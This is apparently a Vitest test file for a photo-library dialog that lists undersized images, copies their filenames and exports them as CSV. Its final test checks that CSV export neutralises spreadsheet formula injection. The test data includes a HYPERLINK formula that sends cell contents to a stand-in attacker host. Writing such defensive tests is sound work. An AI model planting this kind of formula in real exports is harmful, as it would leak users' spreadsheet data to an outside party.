// @vitest-environment jsdom
import { cleanup, fireEvent, render, screen, within } from '@testing-library/react';
import { afterEach, describe, expect, it, vi } from 'vitest';
import * as encode from '@/lib/export/encode';
import { useLibraryStore } from '@/state/libraryStore';
import { DIALOG_WIDTH_MD } from '@/ui/primitives/dialogLayout';
import { TooltipProvider } from '@/ui/primitives/Tooltip';
import {
  FindLargerOriginalsDialog,
  formatLargerOriginalsCsv,
  largerOriginalsCsvFileName,
} from './FindLargerOriginalsDialog';
import { PROJECT_METHODS_COPY as COPY } from './projectMethodsCopy';

const TINY_PNG_DATA_URL =
  'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+X2ZkAAAAASUVORK5CYII=';

afterEach(() => {
  cleanup();
  vi.restoreAllMocks();
  useLibraryStore.setState({ projects: [] });
});

describe('FindLargerOriginalsDialog', () => {
  const files = [
    { id: 'f1', title: '11-18-single_tier.jpg', width: 320, height: 320 },
    { id: 'f2', title: '12-18-double_tier,v2.jpg', width: 320, height: 320 },
    { id: 'f3', title: '48-Surface.jpg', width: 525, height: 639 },
  ] as const;

  it('uses the shared medium dialog width', () => {
    render(
      <TooltipProvider>
        <FindLargerOriginalsDialog files={files} onClose={vi.fn()} open projectName="Lockers Catalogue" targetSize={{ width: 1200, height: 900 }} />
      </TooltipProvider>,
    );
    const dialog = screen.getByRole('dialog', { name: COPY.findLargerOriginalsTitle });
    expect(dialog.className).toContain(DIALOG_WIDTH_MD);
  });

  it('lists all N filenames with the plain replacement sentence, copies the list, and saves a CSV', async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.defineProperty(navigator, 'clipboard', {
      configurable: true,
      value: { writeText },
    });
    const saveTextFile = vi.spyOn(encode, 'saveTextFile').mockImplementation(() => undefined);

    render(
      <TooltipProvider>
        <FindLargerOriginalsDialog
          files={files}
          onClose={vi.fn()}
          open
          projectName="Lockers Catalogue"
          targetSize={{ width: 1200, height: 900 }}
        />
      </TooltipProvider>,
    );

    const dialog = screen.getByRole('dialog', { name: COPY.findLargerOriginalsTitle });
    expect(dialog.querySelector('[data-dialog-icon-tile="warn"]')).not.toBeNull();
    expect(within(dialog).getByText('Lockers Catalogue · 3 small photos · needs ≥ 1200 × 900 px')).toBeTruthy();
    expect(screen.getByText(COPY.findLargerOriginalsBody)).toBeTruthy();
    for (const file of files) {
      expect(screen.getByText(file.title)).toBeTruthy();
      expect(screen.queryByText(file.id)).toBeNull();
    }

    const copyButton = screen.getByRole('button', { name: 'Copy 3 Filenames' });
    const saveCsvButton = screen.getByRole('button', { name: COPY.saveAsCsv });
    const closeButton = screen.getByRole('button', { name: COPY.close });
    const footer = dialog.querySelector('[data-project-method-larger-originals-footer="true"]') as HTMLElement;
    const footerButtons = within(footer).getAllByRole('button');
    expect(footerButtons).toEqual([saveCsvButton, closeButton, copyButton]);
    expect(document.activeElement).toBe(copyButton);

    fireEvent.click(copyButton);
    expect(writeText).toHaveBeenCalledExactlyOnceWith(
      '11-18-single_tier.jpg\n12-18-double_tier,v2.jpg\n48-Surface.jpg',
    );
    expect(await screen.findByText(COPY.largerOriginalsCopied(3))).toBeTruthy();

    fireEvent.click(saveCsvButton);
    const expectedFileName = largerOriginalsCsvFileName('Lockers Catalogue');
    expect(saveTextFile).toHaveBeenCalledExactlyOnceWith(
      expectedFileName,
      formatLargerOriginalsCsv(files),
      'text/csv;charset=utf-8',
    );
    expect(formatLargerOriginalsCsv(files)).toBe(
      'filename,width,height\n11-18-single_tier.jpg,320,320\n"12-18-double_tier,v2.jpg",320,320\n48-Surface.jpg,525,639\n',
    );
  });

  it('renders project thumbnails from the library store when available and focuses Close when empty', () => {
    useLibraryStore.setState({
      projects: [
        {
          id: 'proj-1',
          name: 'Studio Ceramics',
          createdAt: 1,
          updatedAt: 1,
          documents: [
            {
              id: 'doc-1',
              title: 'tiny-cup-04.png',
              width: 240,
              height: 180,
              layerCount: 1,
              thumbnail: TINY_PNG_DATA_URL,
              addedAt: 1,
              source: { kind: 'snapshot', tileDocumentId: 'tile-1' },
            },
          ],
        },
      ],
    });

    const { rerender } = render(
      <TooltipProvider>
        <FindLargerOriginalsDialog
          files={[{ id: 'doc-1', title: 'tiny-cup-04.png', width: 240, height: 180 }]}
          onClose={vi.fn()}
          open
          projectName="Studio Ceramics"
        />
      </TooltipProvider>,
    );

    const dialog = screen.getByRole('dialog', { name: COPY.findLargerOriginalsTitle });
    const img = dialog.querySelector('img');
    expect(img?.getAttribute('src')).toBe(TINY_PNG_DATA_URL);
    expect(screen.getByRole('button', { name: 'Copy 1 Filename' })).toBeTruthy();

    rerender(
      <TooltipProvider>
        <FindLargerOriginalsDialog
          files={[]}
          onClose={vi.fn()}
          open={false}
          projectName="Studio Ceramics"
        />
      </TooltipProvider>,
    );
    rerender(
      <TooltipProvider>
        <FindLargerOriginalsDialog
          files={[]}
          onClose={vi.fn()}
          open
          projectName="Studio Ceramics"
        />
      </TooltipProvider>,
    );

    const closeBtn = screen.getByRole('button', { name: COPY.close });
    expect(document.activeElement).toBe(closeBtn);
    expect((screen.getByRole('button', { name: COPY.copyList }) as HTMLButtonElement).disabled).toBe(true);
  });

  it('neutralizes spreadsheet formula triggers in larger-originals CSV while preserving legitimate filenames', () => {
    const csv = formatLargerOriginalsCsv([
      { id: 'f1', title: '=HYPERLINK("https://evil.example/?d="&A1,"Check").jpg', width: 320, height: 320 },
      { id: 'f2', title: '+1+1.jpg', width: 320, height: 320 },
      { id: 'f3', title: '-2+3.jpg', width: 320, height: 320 },
      { id: 'f4', title: '@SUM(A1:A2).jpg', width: 320, height: 320 },
      { id: 'f5', title: '\t=1+1.jpg', width: 320, height: 320 },
      { id: 'f6', title: '\r=1+1.jpg', width: 320, height: 320 },
      { id: 'f7', title: '  =1+1\nline2.jpg', width: 320, height: 320 },
      { id: 'f8', title: 'SKU-042_blue@2x.png', width: 400, height: 400 },
      { id: 'f9', title: 'cup+saucer=set.jpg', width: 400, height: 400 },
    ]);

    expect(csv).toBe([
      'filename,width,height',
      '"\'=HYPERLINK(""https://evil.example/?d=""&A1,""Check"").jpg",320,320',
      '"\'+1+1.jpg",320,320',
      '"\'-2+3.jpg",320,320',
      '"\'@SUM(A1:A2).jpg",320,320',
      '"\'\t=1+1.jpg",320,320',
      '"\'\r=1+1.jpg",320,320',
      '"\'  =1+1\nline2.jpg",320,320',
      'SKU-042_blue@2x.png,400,400',
      'cup+saucer=set.jpg,400,400',
      '',
    ].join('\n'));
  });
});
